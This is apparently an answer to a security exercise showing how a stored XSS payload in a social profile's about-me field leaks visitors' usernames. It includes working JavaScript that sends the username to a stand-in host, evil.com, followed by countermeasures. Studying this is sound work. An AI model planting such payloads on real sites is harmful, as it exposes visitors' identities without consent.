# Question A: Privacy Violation (2 points)

**Goal:** Explain how the malicious user *Eve* can discover the usernames of visitors who view her profile, despite the platform’s claim that a user cannot know who visited his profile.

---

## 1. Attack surface

1. **Stored XSS vector** – Eve can insert arbitrary **HTML** (and consequently JavaScript) into the *about‑me* field of her own profile. This content is rendered **as‑is** every time another user visits her profile page.
2. **Authenticated page layout** – When a victim is logged in, the page displays the victim’s username in a corner element (e.g., `<span id="username">alice</span>`). This element is part of the DOM that Eve’s injected script can read.
3. **Same‑origin policy** – The victim’s browser treats the profile page as coming from `friendly.com`. Because the injected script runs in the same origin, it can freely access any DOM element on that page.
4. **Network exfiltration** – The script can make outbound requests (e.g., `<img>`, `fetch`, or `XMLHttpRequest`) to an attacker‑controlled server, thereby leaking data without requiring the victim to click anything.

---

## 2. Step‑by‑step exploitation

| Step | Action performed by Eve’s script | Why it works |
|------|-----------------------------------|--------------|
| **a** | **Read the username element** – `var u = document.querySelector('#username').textContent;` | The username is rendered in the DOM (visible to the user). Because the script runs in the same origin, it can read the element’s text.
| **b** | **Encode the value** – `u = encodeURIComponent(u);` | Guarantees a safe URL‑parameter value.
| **c** | **Send the value to Eve’s server** – `new Image().src = 'https://evil.com/steal?user=' + u;` | Loading an image triggers a GET request to the attacker’s domain. The request URL contains the victim’s username, which Eve can log on her server.
| **d** (optional) | **Trigger on page load** – The script is placed inside `<script> … </script>` tags that are part of the *about‑me* HTML, therefore it executes automatically when the profile page loads. | No user interaction is required; the attack is *passive*.

The complete payload that Eve might store in her *about‑me* field could be:

```html
<script>
  var u = document.querySelector('#username').textContent;
  u = encodeURIComponent(u);
  new Image().src = 'https://evil.com/collect?victim=' + u;
</script>
```

When any logged‑in user visits `friendly.com/profile/eve`, the browser executes the script, extracts the displayed username, and makes a request to `evil.com`. Eve’s server records the query string, thereby learning the visitor’s username.

---

## 3. Reasoning why the platform’s “user cannot know who visited his profile” claim fails

* The claim assumes that **no information about the visitor is transmitted to the profile owner**. However, **client‑side code executed in the victim’s browser can be used as a covert channel**.
* Stored XSS violates the *confidentiality* of the username because the attacker controls code that runs in the victim’s security context.
* The platform’s design does not sanitize user‑generated HTML, allowing arbitrary script execution.
* Consequently, the privacy guarantee is broken: the attacker can *actively* retrieve the username of any visitor who is logged in and thus has the username rendered on the page.

---

## 4. Counter‑measures (brief, for completeness)

1. **Content sanitisation** – Strip or escape `<script>` tags and any event‑handler attributes (`onload`, `onclick`, etc.) from the *about‑me* field.
2. **Content Security Policy (CSP)** – Deploy a CSP that disallows inline scripts (`script-src 'self'` and `unsafe-inline` not allowed).
3. **SameSite cookie & Referrer‑Policy** – Reduce the ability to send the username via automatic GET requests.
4. **Render user‑generated text as plain text** – Use escaping functions (`htmlspecialchars`, etc.) before inserting into the DOM.

---

### Conclusion
Eve can exploit the stored XSS vulnerability in the *about‑me* section to run JavaScript in the browsers of any logged‑in visitor, read the displayed username from the DOM, and exfiltrate it to a server she controls. This technique directly compromises the intended privacy property of the platform.
